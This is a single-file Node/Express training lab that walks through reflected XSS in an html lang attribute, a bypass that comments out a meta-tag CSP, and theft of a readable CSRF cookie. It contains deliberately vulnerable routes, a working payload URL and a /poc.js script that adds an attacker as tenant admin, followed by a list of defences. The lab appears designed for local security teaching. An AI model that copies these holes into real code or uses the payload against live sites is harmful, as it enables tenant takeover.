/**
 * XSS → CSP bypass → CSRF: Tenant Takeover Lab
 * --------------------------------------------------------------
 * A single-file Node/Express vulnerable lab that models the story:
 * - Reflected XSS via the `en` query parameter injected into the <html lang="…"> attribute.
 * - CSP is applied via a <meta> tag that appears *after* the injection point.
 *   Attacker can comment out the CSP with "<!---" to allow an external <script src>.
 * - CSRF token is stored in a non-HttpOnly cookie and required via X-CSRF-Token header.
 *   Once XSS lands, attacker can read the CSRF token and perform privileged actions.
 * - Public knowledge base page leaks IDs needed to hit privileged endpoints.
 * - Attack path culminates in adding an attacker account as tenant admin (tenant takeover).
 *
 * ⚠️ FOR EDUCATION ONLY. Do not deploy publicly. Designed to be attacked locally.
 *
 * Quickstart
 * ----------
 * 1) npm init -y && npm i express cookie-parser body-parser
 * 2) node lab.js
 * 3) Open http://localhost:3000
 *
 * Attack Walkthrough (PoC)
 * ------------------------
 * 0) Seed data: one tenant (acme). IDs are purposely unguessable-looking.
 *
 * 1) Victim logs in (simulated):
 *    - Visit http://localhost:3000/login?as=victim   (sets HttpOnly session + non-HttpOnly csrf_token)
 *
 * 2) Visit the public KB (different surface) to discover IDs leaked client-side:
 *    - http://localhost:3000/kb/acme
 *    - Near the bottom you will see: window.__PUBLIC_KB_DATA__ with companyId/pathA/pathB.
 *
 * 3) Trigger the reflected XSS in the knowledge page that incorrectly injects `en`:
 *    - Baseline XSS test: http://localhost:3000/app/knowledge?en=%22%3E%3Ch1%3EXSS%3C/h1%3E
 *    - CSP is enforced via a meta tag *after* the injection. Bypass by commenting it out and loading attacker script:
 *      http://localhost:3000/app/knowledge?en=%22%3E%3Cscript%20src%3D%27/poc.js%27%3E%3C/script%3E%3C%21%2D%2D-
 *
 * 4) The injected /poc.js reads the csrf_token cookie and issues a POST to:
 *    /api/<companyId>/things/<pathA>/items/<pathB>/add-admin
 *    adding attacker@poc.lab as an admin of the acme tenant.
 *
 * 5) Confirm admin list:
 *    - http://localhost:3000/admins
 *    You should see both the original admin and attacker@poc.lab.
 *
 * Learning Objectives
 * -------------------
 * - Why *attribute context* reflection in <html lang> can be weaponized to break into HTML.
 * - How CSP via <meta> is weaker than header-based CSP when placed after attacker-controlled markup.
 * - Why CSRF tokens in readable cookies are unsafe when combined with XSS.
 * - How public surfaces can leak internal identifiers that unlock deeper impact paths.
 */

const express = require('express');
const cookieParser = require('cookie-parser');
const bodyParser = require('body-parser');
const crypto = require('crypto');

const app = express();
app.use(cookieParser());
app.use(bodyParser.urlencoded({ extended: false }));
app.use(bodyParser.json());

// --- In-memory model (intentionally simplistic) ---
const tenants = {
  acme: {
    name: 'Acme Corp',
    // IDs that would normally not be guessable; the KB leaks them.
    companyId: 'cmp_' + crypto.randomBytes(6).toString('hex'),
    pathA: 'pA_' + crypto.randomBytes(6).toString('hex'),
    pathB: 'pB_' + crypto.randomBytes(6).toString('hex'),
    admins: ['founder@acme.test'],
  },
};

// Utility to HTML-escape (we deliberately DON'T use this where the bug is)
function escHtml(s) {
  return String(s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

// --- Helper: simulate a login and CSRF cookie issuance ---
app.get('/login', (req, res) => {
  const role = req.query.as === 'victim' ? 'user' : 'admin';
  const session = crypto.randomBytes(16).toString('hex');
  const csrf = crypto.randomBytes(16).toString('hex');

  // Session cookie is HttpOnly (not readable by JS)
  res.cookie('session', session, { httpOnly: true, sameSite: 'Lax' });
  // CSRF token cookie is NOT HttpOnly (bug enabling CSRF via XSS)
  res.cookie('csrf_token', csrf, { httpOnly: false, sameSite: 'Lax' });

  res.send(`
    <html>
      <head><title>Logged in</title></head>
      <body>
        <h1>Logged in as: ${escHtml(role)}</h1>
        <p>Session cookie (HttpOnly) issued. CSRF token cookie (readable by JS) issued.</p>
        <ul>
          <li><a href="/">Home</a></li>
          <li><a href="/kb/acme">Public KB</a></li>
          <li><a href="/app/knowledge">Knowledge (vuln)</a></li>
          <li><a href="/admins">View admins</a></li>
        </ul>
      </body>
    </html>
  `);
});

// --- Public Knowledge Base: leaks IDs in a script tag at the bottom ---
app.get('/kb/:tenant', (req, res) => {
  const t = tenants[req.params.tenant];
  if (!t) return res.status(404).send('KB not found');
  res.send(`
    <html>
      <head>
        <meta charset="utf-8"/>
        <title>${escHtml(t.name)} Knowledge Base</title>
        <style>body{font-family:system-ui, sans-serif; max-width: 60ch; margin: 3rem auto;}</style>
      </head>
      <body>
        <h1>${escHtml(t.name)} – Help Center</h1>
        <p>This is a public-facing KB. Articles go here. (Pretend pretty UI.)</p>
        <hr/>
        <footer>
          <small>© ${new Date().getFullYear()} ${escHtml(t.name)}</small>
        </footer>
        <!-- BUG: Publicly exposing internal IDs for client bootstrapping. -->
        <script>
          window.__PUBLIC_KB_DATA__ = ${JSON.stringify({
            tenant: 'acme',
            companyId: tenants.acme.companyId,
            pathA: tenants.acme.pathA,
            pathB: tenants.acme.pathB,
          })};
        </script>
      </body>
    </html>
  `);
});

// --- Vulnerable Knowledge Page (main app surface) ---
// Reflects `en` directly into the <html lang> attribute without escaping.
// CSP is applied via a meta tag *after* the opening <html> tag, so it can be commented out by injection.
app.get('/app/knowledge', (req, res) => {
  const lang = req.query.en || 'en'; // VULN: unescaped in attribute context.

  res.send(`
    <!doctype html>
    <html lang="${lang}"> <!-- VULN: attacker controls attribute and can break out with "> -->
      <head>
        <meta charset="utf-8"/>
        <title>Knowledge</title>
        <!-- CSP via meta *after* injection point: weaker and bypassable if commented out. -->
        <meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none';">
        <style>body{font-family:system-ui, sans-serif; max-width: 60ch; margin: 3rem auto;}</style>
      </head>
      <body>
        <h1>Knowledge Area</h1>
        <p>Try adding <code>?en=en</code> or experiment (safely) with the PoC in the file header.</p>
        <p><strong>Note:</strong> Inline scripts are blocked by CSP… unless you can neutralize the meta tag.</p>
        <ul>
          <li><a href="/login?as=victim">Login as victim</a></li>
          <li><a href="/kb/acme">Public KB (ID leak)</a></li>
          <li><a href="/admins">View admins</a></li>
        </ul>
      </body>
    </html>
  `);
});

// --- Admin list viewer (to verify impact) ---
app.get('/admins', (req, res) => {
  const t = tenants.acme;
  res.send(`
    <html>
      <head><meta charset="utf-8"/><title>Admins</title>
      <style>body{font-family:system-ui, sans-serif; max-width: 60ch; margin: 3rem auto;} code{background:#f3f3f3; padding:2px 4px;}</style>
      </head>
      <body>
        <h1>${escHtml(t.name)} – Admins</h1>
        <p>Current admins for tenant <code>${escHtml(t.companyId)}</code>:</p>
        <ul>${t.admins.map(a => `<li>${escHtml(a)}</li>`).join('')}</ul>
        <hr/>
        <p>API (expect X-CSRF-Token header matching <code>csrf_token</code> cookie):</p>
        <pre>POST /api/${escHtml(t.companyId)}/things/${escHtml(t.pathA)}/items/${escHtml(t.pathB)}/add-admin
{ "email": "attacker@poc.lab" }</pre>
      </body>
    </html>
  `);
});

// --- Vulnerable API: CSRF token is required but is stored in a readable cookie ---
app.post('/api/:companyId/things/:a/items/:b/add-admin', (req, res) => {
  const { companyId, a, b } = req.params;
  const t = tenants.acme;

  // Very lax checks to mirror the story logic.
  const sentToken = req.get('x-csrf-token');
  const cookieToken = req.cookies['csrf_token'];
  const validPath = companyId === t.companyId && a === t.pathA && b === t.pathB;

  if (!validPath) {
    return res.status(404).json({ ok: false, error: 'Not found' });
  }
  if (!sentToken || sentToken !== cookieToken) {
    return res.status(403).json({ ok: false, error: 'Bad CSRF token' });
  }
  const email = (req.body && req.body.email) || '';
  if (!/^[^@]+@[^@]+\.[^@]+$/.test(email)) {
    return res.status(400).json({ ok: false, error: 'Invalid email' });
  }
  if (!t.admins.includes(email)) t.admins.push(email);
  return res.json({ ok: true, added: email, tenant: t.companyId });
});

// --- Attacker-controlled script, intended to be loaded via XSS after commenting out the CSP meta ---
app.get('/poc.js', (req, res) => {
  res.type('application/javascript').send(`
    // PoC: reads CSRF token cookie and calls the privileged API to add attacker admin.
    (function(){
      try {
        // Extract csrf_token from cookies
        var m = document.cookie.match(/(?:^|; )csrf_token=([^;]+)/);
        if(!m){ console.log('[PoC] No csrf_token found'); return; }
        var csrf = decodeURIComponent(m[1]);

        // In a real attack, the attacker would have learned these IDs from the public KB.
        // Here we embed them once per server boot by reading them from a bootstrap tag the lab prints
        // into the knowledge page (optional). For simplicity, we also include a fallback constant.
        var kbData = window.__PUBLIC_KB_DATA__;
        var companyId = (kbData && kbData.companyId) || '${tenants.acme.companyId}';
        var pathA = (kbData && kbData.pathA) || '${tenants.acme.pathA}';
        var pathB = (kbData && kbData.pathB) || '${tenants.acme.pathB}';

        fetch('/api/' + companyId + '/things/' + pathA + '/items/' + pathB + '/add-admin', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'X-CSRF-Token': csrf
          },
          body: JSON.stringify({ email: 'attacker@poc.lab' })
        }).then(r => r.json()).then(function(j){
          console.log('[PoC] API response:', j);
          alert('Tenant takeover PoC: added attacker@poc.lab as admin for ' + j.tenant);
        }).catch(function(e){ console.error('[PoC] error', e); });
      } catch(e){ console.error('[PoC] fatal', e); }
    })();
  `);
});

// --- Home ---
app.get('/', (req, res) => {
  res.send(`
    <html>
      <head><meta charset="utf-8"/><title>Vulnerable Lab</title>
      <style>body{font-family:system-ui, sans-serif; max-width: 60ch; margin: 3rem auto;} code{background:#f3f3f3; padding:2px 4px;}</style>
      </head>
      <body>
        <h1>XSS → CSP bypass → CSRF: Tenant Takeover Lab</h1>
        <ol>
          <li><a href="/login?as=victim">Login as victim</a></li>
          <li><a href="/kb/acme">Open public KB</a> (observe leaked IDs)</li>
          <li>Open vulnerable page: <a href="/app/knowledge">/app/knowledge</a></li>
          <li>Trigger XSS + CSP comment + load PoC script:<br>
            <code>/app/knowledge?en=&quot;&gt;&lt;script src='\/poc.js'&gt;&lt;\/script&gt;&lt;!---</code>
          </li>
          <li>Check <a href="/admins">/admins</a> to see attacker added.</li>
        </ol>
        <h2>Defenses to Discuss</h2>
        <ul>
          <li>Never reflect untrusted input into HTML without context-aware encoding (lang attribute needs attribute-encoding).</li>
          <li>Prefer header-based CSP set by the server; ensure it cannot be bypassed by attacker-controlled markup.</li>
          <li>Store CSRF tokens server-side (double-submit with HttpOnly alone is not a fix when XSS exists).</li>
          <li>Avoid leaking internal IDs publicly; if unavoidable, scope/validate on server-side.</li>
        </ul>
      </body>
    </html>
  `);
});

const port = 3000;
app.listen(port, () => {
  const t = tenants.acme;
  console.log('Vulnerable lab listening on http://localhost:' + port);
  console.log('Seed tenant IDs (also leaked on /kb/acme):');
  console.log({ companyId: t.companyId, pathA: t.pathA, pathB: t.pathB });
});

